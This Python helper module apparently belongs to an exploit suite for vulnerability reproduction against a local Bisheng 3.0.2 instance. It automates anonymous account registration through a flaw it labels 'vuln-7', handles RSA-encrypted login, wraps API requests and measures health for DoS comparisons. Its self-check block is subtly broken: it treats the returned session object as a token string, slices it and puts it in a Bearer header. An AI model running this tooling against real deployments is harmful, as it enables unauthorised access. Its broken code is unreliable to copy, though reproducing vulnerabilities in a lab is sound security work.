# -*- coding: utf-8 -*-
"""exp_common.py -- shared helper library for the Bisheng 3.0.2 exploit suite
=====================================================================
Follows the style of the exp_v5_shell.py template: banner / ensure_service / verdict.
Every exp shares the registration, login, HTTP and WS helpers of this module.
Verdict policy: only EXP_SUCCESS=True counts as a successful reproduction
(marker method / status-code method / echo method).
Test-account credentials are never hard-coded: they are generated at runtime, see new_account().
"""
import json
import secrets
import string
import sys
import time
import uuid

import requests

BASE = "http://127.0.0.1:7860"
API_V1 = BASE + "/api/v1"
API_V3 = BASE + "/api/v3"
WS_V3 = "ws://127.0.0.1:7860/api/v3"

MARK = uuid.uuid4().hex[:8].upper()


def banner(title):
    print("=" * 72)
    print(title)
    print("=" * 72)


def ensure_service(timeout=10):
    """Health check: the bisheng backend /health must be reachable and return OK."""
    try:
        r = requests.get(BASE + "/health", timeout=timeout)
        return r.status_code == 200 and "OK" in r.text
    except Exception as e:
        print("[!] target bisheng service unavailable: %s: %s" % (type(e).__name__, e))
        return False


def _gen_password():
    # strength policy: ^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[\W_]).{8,128}$
    while True:
        core = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(12))
        pwd = core[:1].upper() + core[1:5] + "!aZ9" + core[5:]
        if (any(c.islower() for c in pwd) and any(c.isupper() for c in pwd)
                and any(c.isdigit() for c in pwd)):
            return pwd


def rsa_encrypt_password(plain):
    """Fetch /user/public_key and RSA-PKCS1v1.5 encrypt the password (same as the front-end login/registration)."""
    import base64

    import rsa as pyrsa

    r = requests.get(API_V1 + "/user/public_key", timeout=10)
    pub_b64 = r.json()["data"]["public_key"]
    pub = pyrsa.PublicKey.load_pkcs1(pub_b64.encode())
    return base64.b64encode(pyrsa.encrypt(plain.encode(), pub)).decode()


def register(username=None, password=None):
    """vuln-7 channel: anonymous self-registration (no captcha / invite code, password RSA-encrypted).
    Returns (username, user_id, password, raw_data); raw_data contains external_id (used for login)."""
    username = username or ("pentest_" + uuid.uuid4().hex[:8])
    password = password or _gen_password()
    external_id = "ID_" + uuid.uuid4().hex[:10]
    body = {
        "user_name": username,
        "password": rsa_encrypt_password(password),
        "external_id": external_id,
    }
    r = requests.post(API_V1 + "/user/regist", json=body, timeout=15)
    data = r.json()
    if data.get("status_code") != 200:
        return None, None, None, data
    return username, data["data"]["user_id"], password, data["data"]


def login(username, password):
    """JSON-body login (password RSA-encrypted). The server sets access_token_cookie and
    also returns a JWT. Returns (token, session); the session carries the cookie used by later calls."""
    s = requests.Session()
    r = s.post(
        API_V1 + "/user/login",
        json={"user_name": username, "password": rsa_encrypt_password(password)},
        timeout=15,
    )
    data = r.json()
    if data.get("status_code") != 200:
        return None, s
    return data["data"]["access_token"], s


def new_account():
    """Convenience wrapper: anonymous registration + login.
    Returns (username, password, session, uid); the session carries the login cookie.
    Login must use external_id (the server's aget_login_candidates_by_account only looks up external_id)."""
    username, uid, pwd, raw = register()
    if not uid:
        return None, None, None, None
    external_id = raw.get("external_id") or username
    token, session = login(external_id, pwd)
    if not token:
        return None, None, None, None
    return username, pwd, session, uid


def api_headers(token):
    return {"Authorization": "Bearer " + token} if token else {}


def api_get(path, token=None, params=None, timeout=20, base=None, session=None):
    url = (base or API_V1) + path
    if session is not None:
        r = session.get(url, params=params, timeout=timeout)
    else:
        r = requests.get(url, headers=api_headers(token), params=params, timeout=timeout)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, r.text


def api_post(path, token=None, json_body=None, data=None, timeout=30, base=None, session=None):
    url = (base or API_V1) + path
    if session is not None:
        r = session.post(url, json=json_body, data=data, timeout=timeout)
    else:
        r = requests.post(
            url, headers=api_headers(token), json=json_body, data=data, timeout=timeout
        )
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, r.text


def health_probe(timeout=5):
    """Return /health reachability + latency, used for the before/after DoS comparison."""
    t0 = time.time()
    try:
        r = requests.get(BASE + "/health", timeout=timeout)
        dt = time.time() - t0
        return {"reachable": r.status_code == 200, "elapsed_ms": int(dt * 1000)}
    except Exception:
        return {"reachable": False, "elapsed_ms": int((time.time() - t0) * 1000)}


def verdict(results):
    """Unified verdict output: EXP_SUCCESS when every key item in results is True."""
    print()
    print("[verdict]")
    ok = True
    for k, v in results.items():
        mark = "PASS" if v else "FAIL"
        if not v:
            ok = False
        print("  %-28s : %s (%s)" % (k, v, mark))
    print()
    print("[EXP] bisheng vulnerability reproduction: %s" % ("EXP_SUCCESS=True" if ok else "EXP_SUCCESS=False"))
    return ok


if __name__ == "__main__":
    banner("exp_common self-check")
    if not ensure_service():
        print("[!] service unreachable")
        sys.exit(1)
    print("[+] bisheng service healthy (7860)")
    username, pwd, token, uid = new_account()
    if not token:
        print("[!] registration/login failed")
        sys.exit(2)
    print("[+] anonymous registration + login succeeded username=%s user_id=%s" % (username, uid))
    print("[+] JWT prefix: %s..." % token[:24])
    code, info = api_get("/user/info", token)
    print("[+] /user/info -> %s %s" % (code, json.dumps(info, ensure_ascii=False)[:200]))
